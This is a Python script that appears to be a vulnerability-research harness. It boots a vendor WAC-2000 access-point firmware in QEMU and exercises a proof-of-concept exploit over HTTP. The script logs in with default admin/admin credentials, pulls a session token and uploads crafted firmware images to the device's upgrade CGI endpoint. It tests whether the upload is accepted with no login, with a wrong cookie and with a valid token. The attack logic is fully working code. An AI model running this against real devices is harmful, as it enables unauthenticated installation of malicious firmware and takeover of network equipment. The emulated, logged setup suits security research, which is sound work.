#!/usr/bin/env python3
"""Host driver: boot the vendor WAC-2000 userland in qemu-system-mipsel and run the
firmware-update PoC over HTTP against the live emulated device.

Steps (all requests are plain HTTP through the QEMU host forward 127.0.0.1:<port>):
  0. GET  /                                                   (web UI reachable)
  A. POST /cgi-bin/dev_manage?opcode=4 ...  crafted image, no login, no cookie
  1. POST /cgi-bin/login            opcode=1&username=admin&password=admin  (default credentials)
  B. POST /cgi-bin/dev_manage?opcode=4 ...  crafted image, wrong cookie value
  C. POST /cgi-bin/dev_manage?opcode=4 ...  crafted image with the admin session token
  D. POST /cgi-bin/dev_manage?opcode=4 ...  modified image with stale header MD5 + valid token

Every raw response is saved.  The guest serial console is saved as console.log.
Env: W = scratch dir (boot.cpio.gz, poc images), O = output dir.
"""
import datetime, hashlib, http.client, json, os, pathlib, re, shlex, signal, socket, subprocess as sp, sys, time

P = pathlib.Path
O = P(os.environ["O"])
W = P(os.environ["W"])


def utc():
    return datetime.datetime.now(datetime.timezone.utc).isoformat()


def log(*a):
    print(utc(), *a, flush=True)


for s in (signal.SIGHUP, signal.SIGTERM):
    signal.signal(s, lambda s, f: sys.exit(128 + s))

if str(W.parent) + "/" in sp.run(["pgrep", "-a", "qemu-system"], stdout=sp.PIPE, text=True).stdout:
    sys.exit("a QEMU VM of this job is already running")
with socket.socket() as t:
    t.bind(("127.0.0.1", 0))
    port = t.getsockname()[1]
guest, host = "192.168.188.1", "127.0.0.1:%d" % port
console = O / "console.log"
console.write_bytes(b"")
cmd = ["/usr/bin/qemu-system-mipsel", "-M", "malta", "-cpu", "24Kf", "-m", "256", "-smp", "1", "-accel", "tcg",
       "-display", "none", "-monitor", "none", "-serial", "file:" + str(console), "-serial", "null", "-no-reboot",
       "-kernel", str(P.home() / "datasets/kernels/vmlinux-4.19.0-21-4kc-malta"), "-initrd", str(W / "boot.cpio.gz"),
       "-append", "console=ttyS0,115200 rdinit=/b11/pre rootfstype=ramfs panic=0 loglevel=7",
       "-nic", "user,model=pcnet,restrict=on,net=192.168.188.0/24,host=192.168.188.2,hostfwd=tcp:%s-%s:80" % (host, guest),
       "-nic", "user,model=pcnet,restrict=on,net=10.7.0.0/24,mac=52:54:00:12:34:57",
       "-pidfile", str(W / "vm.pid")]
(O / "qemu.cmd").write_text(shlex.join(cmd) + "\n")
state = {"start": utc(), "host": host, "steps": []}


def request(label, method, path, body=None, headers=None, note=""):
    c = http.client.HTTPConnection("127.0.0.1", port, timeout=180)
    h = {"Host": guest, "Connection": "close"}
    h.update(headers or {})
    t0 = time.monotonic()
    c.request(method, path, body=body, headers=h)
    r = c.getresponse()
    data = r.read()
    c.close()
    raw = (("HTTP/1.1 %d %s\r\n" % (r.status, r.reason)) + "".join("%s: %s\r\n" % kv for kv in r.getheaders()) + "\r\n").encode() + data
    (O / (label + ".http")).write_bytes(raw)
    d = {"step": label, "request": "%s %s" % (method, path), "note": note, "status": r.status,
         "seconds": round(time.monotonic() - t0, 2), "response_bytes": len(data), "file": label + ".http"}
    shown = data[:600]
    if b"\x00" in shown:
        shown = b"<binary, %d bytes>" % len(data)
    d["response_head"] = shown.decode("latin1")
    state["steps"].append(d)
    log("STEP", json.dumps(d)[:1500])
    return r.status, data


def upload(label, image, cookie, note):
    data = (W / "poc" / image).read_bytes()
    b = "----B11PoCBoundary7f3a"
    body = (("--%s\r\nContent-Disposition: form-data; name=\"filename\"; filename=\"%s\"\r\n"
             "Content-Type: application/octet-stream\r\n\r\n" % (b, image)).encode()
            + data + ("\r\n--%s--\r\n" % b).encode())
    h = {"Content-Type": "multipart/form-data; boundary=" + b}
    if cookie:
        h["Cookie"] = "stork=" + cookie
    return request(label, "POST", "/cgi-bin/dev_manage?opcode=4&UPGRADE_RESET=0&UPGRADE_HOUR=0&UPGRADE_MIN=0",
                   body, h, "%s (image md5 %s)" % (note, hashlib.md5(data).hexdigest()))


def wait(marker, deadline):
    while time.monotonic() < deadline:
        time.sleep(0.5)
        if console.read_bytes().find(marker) >= 0:
            return True
        if p.poll() is not None:
            return False
    return False


with (O / "qemu.stderr").open("wb") as err:
    p = sp.Popen(cmd, stdin=sp.DEVNULL, stdout=err, stderr=err)
    try:
        state["pid"] = p.pid
        log("VM PID", p.pid, "hostfwd", host, "->", guest + ":80")
        if not wait(b"+++ POCWATCH armed END +++", time.monotonic() + 150):
            state["outcome"] = "guest did not reach the armed state"
            log(state["outcome"])
            raise SystemExit
        st, _ = request("index", "GET", "/", note="web UI reachable (vendor lighttpd 1.4.50)")

        def counts():
            c = console.read_bytes()
            return {"sysupgrade_invoked": c.count(b"B11-POC: /bin/sysupgrade args="),
                    "delayreboot_called": c.count(b"B11-POC: /sbin/delayreboot.sh args="),
                    "flash_writes": c.count(b" DETECTED (guest uptime"),
                    "staged_images": c.count(b"+++ STAGED IMAGE /var/upgrade_sw.bin")}

        def step(label, image, cookie, note, settle=10):
            before = counts()
            upload(label, image, cookie, note)
            time.sleep(settle)
            after = counts()
            state["steps"][-1]["guest_delta"] = {k: after[k] - before[k] for k in after}
            log("GUEST DELTA", label, json.dumps(state["steps"][-1]["guest_delta"]))

        # A) completely unauthenticated: fresh boot, no login, no Cookie header
        step("A_no_login_no_cookie", "poc_accepted.bin", None,
             "UNAUTHENTICATED: crafted image (header MD5 recomputed), no prior login, no Cookie header")
        # default credentials
        st, body = request("login", "POST", "/cgi-bin/login", b"opcode=1&username=admin&password=admin",
                           {"Content-Type": "application/x-www-form-urlencoded"},
                           "factory default credentials admin/admin from etc_ro/defconfig/def_misc.conf:5-6")
        m = re.search(rb'"token"\s*:\s*"([^"]*)"', body)
        token = m.group(1).decode() if m else ""
        state["token_in_login_response"] = token
        state["token_store_wait"] = wait(b"+++ TOKEN STORE END +++", time.monotonic() + 20)
        text = console.read_bytes().decode("latin1")
        blk = text.rsplit("+++ TOKEN STORE /var/usertoken", 1)[-1] if "+++ TOKEN STORE /var/usertoken" in text else ""
        cands = re.findall(r"\b[0-9a-fA-F]{16}\b", blk) or re.findall(r"\b[0-9a-fA-F]{8,64}\b", blk)
        state["token_store_candidates"] = cands
        token = token or (cands[0] if cands else "")
        state["token_used"] = token
        log("token in login response:", repr(state["token_in_login_response"]), "token-store candidates:", cands)
        # B) logged in (session exists for this client IP) but a wrong cookie value
        step("B_wrong_cookie", "poc_accepted.bin", "0000000000000000", "crafted image, wrong session cookie stork=0000000000000000")
        # C) the session token of the admin/admin login
        step("C_valid_token", "poc_accepted.bin", token, "crafted image (header MD5 recomputed) with the admin session token")
        # D) control: same payload modification, official MD5 left in the header
        step("D_badmd5_valid_token", "poc_badmd5.bin", token, "control: same modification, official MD5 left in header, valid token")
        state["final_seen"] = wait(b"+++ POCWATCH final", time.monotonic() + 260)
    finally:
        if p.poll() is None:
            log("SIGTERM", p.pid)
            p.terminate()
            try:
                p.wait(10)
            except sp.TimeoutExpired:
                p.kill()
                p.wait()
        state.update(end=utc(), qemu_exit=p.returncode)
        (O / "result.json").write_text(json.dumps(state, indent=2) + "\n")
        log("VM reaped", p.pid, "return code", p.returncode)
